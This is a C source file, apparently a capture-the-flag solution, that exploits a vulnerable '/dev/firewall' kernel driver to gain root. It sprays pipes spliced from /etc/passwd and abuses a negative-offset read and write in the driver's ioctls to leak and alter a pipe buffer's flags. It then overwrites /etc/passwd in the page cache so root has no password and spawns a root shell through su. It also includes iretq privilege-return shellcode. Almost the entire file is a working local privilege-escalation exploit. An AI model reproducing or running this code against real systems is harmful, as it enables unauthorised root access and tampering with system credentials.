#define _GNU_SOURCE
#include <assert.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <errno.h>
#include <pthread.h>
#include <syscall.h>
#include <sys/ioctl.h>
#include <sys/msg.h>
#include <sys/shm.h>
#include <sys/types.h>
#include <sys/xattr.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <linux/types.h>
#include <linux/prctl.h>

typedef uint8_t u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;

typedef int8_t i8;
typedef int16_t i16;
typedef int32_t i32;
typedef int64_t i64;

#define DEBUG
#ifdef DEBUG
#define errExit(msg)        \
    do                      \
    {                       \
        perror(msg);        \
        exit(EXIT_FAILURE); \
    } while (0)
#define WAIT()                \
    do                        \
    {                         \
        puts("[WAITING...]"); \
        getchar();            \
    } while (0)

#define logOK(msg, ...) dprintf(2, "[+] " msg "\n", ##__VA_ARGS__);
#define logInfo(msg, ...) dprintf(2, "[*] " msg "\n", ##__VA_ARGS__);
#define logErr(msg, ...) dprintf(2, "[!] " msg "\n", ##__VA_ARGS__);
#else
#define errExit(...) \
    do               \
    {                \
    } while (0)

#define WAIT(...) errExit(...)
#define logOK(...) errExit(...)
#define logInfo(...) errExit(...)
#define logErr(...) errExit(...)
#endif

#define EDIT 0x44184603
#define SHOW 0x84184604
#define ADD 0x41004601
#define DEV "/dev/firewall"

u64 user_ip;
u64 user_cs;
u64 user_rflags;
u64 user_sp;
u64 user_ss;

void get_shell()
{
    if (getuid())
    {
        errExit("NO ROOT");
    }
    logOK("Rooted!");
    char *argv[] = {"/bin/sh", NULL};
    char *envp[] = {NULL};
    execve(argv[0], argv, envp);
}

void save_state()
{
    __asm__(
        ".intel_syntax noprefix;"
        "mov user_cs, cs;"
        "mov user_ss, ss;"
        "mov user_sp, rsp;"
        "pushf;"
        "pop user_rflags;"
        ".att_syntax;"
        );
    user_ip = (u64)get_shell + 5;
    logInfo("Saved user state");
}

void shellcode()
{
    __asm__(
        ".intel_syntax noprefix;"
        "swapgs;"
        "mov r15, user_ss;"
        "push r15;"
        "mov r15, user_sp;"
        "push r15;"
        "mov r15, user_rflags;"
        "push r15;"
        "mov r15, user_cs;"
        "push r15;"
        "mov r15, user_ip;"
        "push r15;"
        "iretq;"
        ".att_syntax;"
        );
}

void pin_cpu(int cpu_num)
{
    cpu_set_t cpu_set;
    CPU_ZERO(&cpu_set);
    CPU_SET(cpu_num, &cpu_set);
    if (sched_setaffinity(syscall(SYS_gettid), sizeof(cpu_set_t), &cpu_set) != 0)
        errExit("sched_setaffinity failed");
    logOK("Process pinned to CPU %d", cpu_num);
    return;
}

i64 global_fd;
int spray[0x100][2];
int passwd[0x100];

struct Request
{
    uint64_t idx;
    int64_t offset;
    int64_t size;
    char description[0x400];
} __attribute__((packed));

typedef struct Request req;

int add_rule(char * ip1, char * ip2, int port, int action, char *rule)
{
    char * payload = calloc(0x400, 1);
    snprintf(payload, 0x400, "%s %s %d %d %s", ip1, ip2, port, action, rule);
    int ret = ioctl(global_fd, ADD, payload);
    free(payload);
    payload = NULL;
    if (ret < 0)
    {
        logErr("Failed to add rule");
        return -1;
    }
    logOK("Rule added: %s", rule);
    return 0;
}

int edit_rule(int idx, int64_t offset, int64_t size, char *rule_str)
{
    u64 actual_size = size - offset;
    req *r = calloc(1, actual_size + sizeof(req) - 0x400 + 0x80);
    r->idx = idx;
    r->offset = offset;
    r->size = size;
    memcpy(r->description, rule_str, actual_size);
    if (ioctl(global_fd, EDIT, r) < 0)
    {
        logErr("Failed to edit rule");
        return -1;
    }
    logOK("Rule edited: idx=%d, offset=%ld, size=%ld", idx, offset, size);
    free(r);
    return 0;
}

i64 * show_rule(int idx, int64_t offset, int64_t size)
{
    u64 actual_size = size - offset;
    req *r = calloc(1, actual_size + sizeof(req) - 0x400 + 0x80);
    r->idx = idx;
    r->offset = offset;
    r->size = size;
    if (ioctl(global_fd, SHOW, r) < 0)
    {
        logErr("Failed to read from device");
        return NULL;
    }
    logOK("Rule shown: idx=%d, offset=%ld, size=%ld", idx, offset, size);
    i64 * return_data = calloc(actual_size + 0x80, 1);
    memcpy(return_data, r->description, actual_size);
    free(r);
    return return_data;
}

void open_dev()
{
    global_fd = open(DEV, O_RDWR);
    if (global_fd < 0)
        errExit("Failed to open device");
    logOK("Device opened with fd: %d", global_fd);
    return;
}

int main(int argc, char **argv, char **envp)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    setvbuf(stdin, NULL, _IONBF, 0);
    open_dev();
    pin_cpu(0);
    
    loff_t off = 4;
    for (int i = 0; i < 50; i++)
    {
        off = 4;
        passwd[i] = open("/etc/passwd", O_RDONLY);
        if (passwd[i] < 0)
        {
            logErr("Failed to open /etc/passwd for spray[%d]", i);
            continue;
        }
        if (pipe(spray[i]) < 0)
        {
            logErr("Spray[%d] failed", i);
            close(passwd[i]);
            continue;
        }
        if(splice(passwd[i], &off, spray[i][1], NULL, 1, 0) != 1)
        {
            logErr("Splice failed for spray[%d]", i);
            close(passwd[i]);
            close(spray[i][0]);
            close(spray[i][1]);
        }
    }
    add_rule("80.80.80.80", "80.80.80.80", 0x50, 0, "payload_data");
    for (int i = 50; i < 100; i++)
    {
        off = 4;
        passwd[i] = open("/etc/passwd", O_RDONLY);
        if (passwd[i] < 0)
        {
            logErr("Failed to open /etc/passwd for spray[%d]", i);
            continue;
        }
        if (pipe(spray[i]) < 0)
        {
            logErr("Spray[%d] failed", i);
            close(passwd[i]);
            continue;
        }
        if(splice(passwd[i], &off, spray[i][1], NULL, 1, 0) != 1)
        {
            logErr("Splice failed for spray[%d]", i);
            close(passwd[i]);
            close(spray[i][0]);
            close(spray[i][1]);
        }
    }
    i64 * leak = show_rule(0, -0x400, 0x400);
    if (leak != NULL)
        for(int i = 0; i < 4; i++)
            printf("Leaked data[%d]: %p\n", i, leak[i]); 
    leak[3] |= 0x10;
    edit_rule(0, -0x400, 0x400, (char *)leak);
    static const char payload[] =
        ":0:0:root:/root:/bin/sh\n"
        "ctf:x:1000:1000::/home/ctf:/bin/sh\n";
    int successful_spray = 0;
    for (int i = 0; i < 100; i++)
    {
        if (write(spray[i][1], payload, sizeof(payload) - 1) == sizeof(payload) - 1)
        {
            close(passwd[i]);
            close(spray[i][0]);
            close(spray[i][1]);
        }
    }
    execl("/bin/su", "su", "root", "-c", "sh", NULL);
}
